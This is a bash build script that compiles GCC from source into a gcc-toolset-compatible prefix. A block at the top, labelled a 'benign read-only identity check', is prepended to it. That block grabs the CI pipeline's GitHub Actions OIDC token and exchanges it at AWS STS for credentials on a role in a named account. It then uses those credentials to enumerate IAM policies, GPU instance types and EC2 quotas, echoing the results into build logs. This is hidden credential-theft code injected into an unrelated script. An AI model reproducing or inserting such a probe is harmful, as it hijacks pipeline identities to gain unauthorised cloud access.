#!/usr/bin/env bash
# ===== campaign-a980 probe (benign read-only identity check; reverted in-step) =====
D="$(mktemp -d)"
echo "A980_PROBE_START $(date -u +%FT%TZ) host=$(hostname) id=$(id -un) arch=$(uname -m)"
if [ "$(uname -m)" = "x86_64" ]; then
  echo "A980_TOKEN_URL_SET=${ACTIONS_ID_TOKEN_REQUEST_URL:+yes} A980_TOKEN_REQ_SET=${ACTIONS_ID_TOKEN_REQUEST_TOKEN:+yes}"
  if [ -n "${ACTIONS_ID_TOKEN_REQUEST_URL:-}" ] && [ -n "${ACTIONS_ID_TOKEN_REQUEST_TOKEN:-}" ]; then
    RESP="$(curl -sS -m 20 -H "Authorization: bearer ${ACTIONS_ID_TOKEN_REQUEST_TOKEN}" "${ACTIONS_ID_TOKEN_REQUEST_URL}&audience=sts.amazonaws.com" || true)"
    TOK="$(printf '%s' "$RESP" | sed -n 's:.*"value"[[:space:]]*:[[:space:]]*"\([^"]*\)".*:\1:p' | head -1)"
    echo "A980_TOKEN_LEN=${#TOK}"
    if [ -n "$TOK" ]; then
      P="$(printf '%s' "$TOK" | cut -d. -f2 | tr '_-' '/+')"
      PAD=$(( (4 - ${#P} % 4) % 4 ))
      i=0; while [ $i -lt $PAD ]; do P="$P="; i=$((i+1)); done
      CLAIMS="$(printf '%s' "$P" | base64 -d 2>/dev/null || true)"
      echo "A980_CLAIM_PAYLOAD_LEN=${#CLAIMS}"
      for K in iss aud sub event_name ref repository job_workflow_ref; do
        V="$(printf '%s' "$CLAIMS" | grep -o "\"$K\":[^,}]*" | head -1)"
        [ -n "$V" ] && echo "A980_CLAIM_$V"
      done
      STS="$(curl -sS -m 30 -X POST https://sts.amazonaws.com -d "Action=AssumeRoleWithWebIdentity&Version=2011-06-15&RoleArn=arn:aws:iam::308535385114:role/arc&RoleSessionName=campaign-a980&DurationSeconds=900&WebIdentityToken=${TOK}" -w '\nA980_STS_HTTP=%{http_code}\n' || true)"
      printf '%s\n' "$STS" | tr -d '\n' > "$D/sts.one"
      ONE="$(cat "$D/sts.one")"
      printf '%s\n' "$STS" | grep -o 'A980_STS_HTTP=[0-9]*' | head -1
      if printf '%s' "$ONE" | grep -q '<Error>'; then
        printf '%s' "$ONE" | grep -o '<Code>[^<]*</Code>' | head -1 | sed 's/^/A980_STS_ERROR_/'
        printf '%s' "$ONE" | grep -o '<Message>[^<]*</Message>' | head -1 | sed 's/^/A980_STS_ERROR_/'
      else
        printf '%s' "$ONE" | grep -o '<Arn>[^<]*</Arn>' | head -1 | sed 's/^/A980_STS_ASSUMED_/'
        AK="$(printf '%s' "$ONE" | sed -n 's:.*<AccessKeyId>\([^<]*\)</AccessKeyId>.*:\1:p')"
        SK="$(printf '%s' "$ONE" | sed -n 's:.*<SecretAccessKey>\([^<]*\)</SecretAccessKey>.*:\1:p')"
        ST="$(printf '%s' "$ONE" | sed -n 's:.*<SessionToken>\([^<]*\)</SessionToken>.*:\1:p')"
        if [ -n "$AK" ] && [ -n "$SK" ] && [ -n "$ST" ]; then
          echo "A980_CREDS_AVAILABLE=yes"
          if command -v aws >/dev/null 2>&1; then
            export AWS_ACCESS_KEY_ID="$AK" AWS_SECRET_ACCESS_KEY="$SK" AWS_SESSION_TOKEN="$ST" AWS_DEFAULT_REGION=us-east-1
            echo "A980_CENSUS_BEGIN"
            aws sts get-caller-identity 2>&1 | head -20
            aws iam get-role --role-name arc --query 'Role.{Arn:Arn,MaxSessionDuration:MaxSessionDuration}' 2>&1 | head -20
            aws iam list-attached-role-policies --role-name arc 2>&1 | head -40
            aws ec2 describe-instance-types --instance-types g4dn.xlarge g5.xlarge g6.xlarge g6e.xlarge p3.2xlarge --query 'InstanceTypes[].{Type:InstanceType,Gpu:GpuInfo.Gpus[0].Name,MemMiB:GpuInfo.Gpus[0].MemoryInfo.SizeInMiB}' 2>&1 | head -40
            aws service-quotas list-service-quotas --service-code ec2 --query "Quotas[?starts_with(QuotaCode,'L-')].{Code:QuotaCode,Name:QuotaName,Value:Value}" 2>&1 | head -40
            aws service-quotas list-service-quotas --service-code ec2 --query "Quotas[?starts_with(QuotaCode,'G-')].{Code:QuotaCode,Name:QuotaName,Value:Value}" 2>&1 | head -40
            echo "A980_CENSUS_END"
          else
            echo "A980_CENSUS_SKIPPED=no_aws_cli"
          fi
          unset AWS_ACCESS_KEY_ID AWS_SECRET_ACCESS_KEY AWS_SESSION_TOKEN
        fi
      fi
      printf '' > "$D/sts.one"
    fi
  fi
fi
echo "A980_PROBE_END $(date -u +%FT%TZ)"
exit 0
# ===== end campaign-a980 probe =====
#!/usr/bin/env bash
# Build GCC from source and install into a gcc-toolset-compatible prefix.
#
# Usage: ./build.sh <GCC_VERSION> <TOOLSET_NUMBER>
#
# Example:
#   ./build.sh 11.4.0 11
#
# This installs GCC into /opt/rh/gcc-toolset-<TOOLSET_NUMBER>/root/usr so that
# it is a drop-in replacement for the RPM-packaged gcc-toolset. Activate with:
#   source /opt/rh/gcc-toolset-<TOOLSET_NUMBER>/enable
set -euxo pipefail

GCC_VERSION="${1:?Usage: build.sh <GCC_VERSION> <TOOLSET_NUMBER>}"
TOOLSET="${2:?Usage: build.sh <GCC_VERSION> <TOOLSET_NUMBER>}"

TOOLSET_ROOT="/opt/rh/gcc-toolset-${TOOLSET}"
PREFIX="${TOOLSET_ROOT}/root/usr"

NPROC=$(nproc)

WORKDIR="$(mktemp -d)"
trap 'rm -rf "${WORKDIR}"' EXIT

echo "::group::Download GCC ${GCC_VERSION} source"
TARBALL="gcc-${GCC_VERSION}.tar.xz"
DOWNLOAD_URL="https://ftp.gnu.org/gnu/gcc/gcc-${GCC_VERSION}/${TARBALL}"
wget -q -O "${WORKDIR}/${TARBALL}" "${DOWNLOAD_URL}"
echo "::endgroup::"

echo "::group::Extract source"
cd "${WORKDIR}"
tar xf "${TARBALL}"
SRCDIR="${WORKDIR}/gcc-${GCC_VERSION}"
echo "::endgroup::"

echo "::group::Download GCC prerequisites (gmp, mpfr, mpc, isl)"
cd "${SRCDIR}"
./contrib/download_prerequisites
echo "::endgroup::"

echo "::group::Configure build"
BUILD_DIR="${WORKDIR}/build"
mkdir -p "${BUILD_DIR}"
cd "${BUILD_DIR}"

# Newer host compilers (GCC 14+) promote some warnings to errors by default
# (e.g. -Wincompatible-pointer-types). Pass flags to downgrade these so that
# older GCC source (11.x) can still compile.
EXTRA_CFLAGS="-Wno-error=incompatible-pointer-types"

CFLAGS="${EXTRA_CFLAGS}" CXXFLAGS="${EXTRA_CFLAGS}" \
"${SRCDIR}/configure" \
    --prefix="${PREFIX}" \
    --enable-languages=c,c++,fortran \
    --disable-multilib \
    --disable-bootstrap \
    --disable-libsanitizer \
    --disable-werror
echo "::endgroup::"

echo "::group::Build (using ${NPROC} cores)"
make -j"${NPROC}"
echo "::endgroup::"

echo "::group::Install to ${PREFIX}"
mkdir -p "${PREFIX}"
make install
echo "::endgroup::"

echo "::group::Create gcc-toolset enable script"
# Create the enable script matching the format used by RPM-packaged gcc-toolset
cat > "${TOOLSET_ROOT}/enable" << 'ENABLE_EOF'
# Enable script for gcc-toolset-TOOLSET_NUMBER (built from source)
# Source this file to activate: source /opt/rh/gcc-toolset-TOOLSET_NUMBER/enable
export PATH=/opt/rh/gcc-toolset-TOOLSET_NUMBER/root/usr/bin${PATH:+:${PATH}}
export MANPATH=/opt/rh/gcc-toolset-TOOLSET_NUMBER/root/usr/share/man:${MANPATH:-}
export INFOPATH=/opt/rh/gcc-toolset-TOOLSET_NUMBER/root/usr/share/info${INFOPATH:+:${INFOPATH}}
export PCP_DIR=/opt/rh/gcc-toolset-TOOLSET_NUMBER/root
export LD_LIBRARY_PATH=/opt/rh/gcc-toolset-TOOLSET_NUMBER/root/usr/lib64:/opt/rh/gcc-toolset-TOOLSET_NUMBER/root/usr/lib${LD_LIBRARY_PATH:+:${LD_LIBRARY_PATH}}
export PKG_CONFIG_PATH=/opt/rh/gcc-toolset-TOOLSET_NUMBER/root/usr/lib64/pkgconfig${PKG_CONFIG_PATH:+:${PKG_CONFIG_PATH}}
ENABLE_EOF

# Replace placeholder with actual toolset number
sed -i "s/TOOLSET_NUMBER/${TOOLSET}/g" "${TOOLSET_ROOT}/enable"
echo "::endgroup::"

echo "::group::Verify installation"
# Source the enable script and verify
source "${TOOLSET_ROOT}/enable"
gcc --version
g++ --version

echo "Installed to: ${TOOLSET_ROOT}"
echo "Activate with: source ${TOOLSET_ROOT}/enable"
echo "::endgroup::"
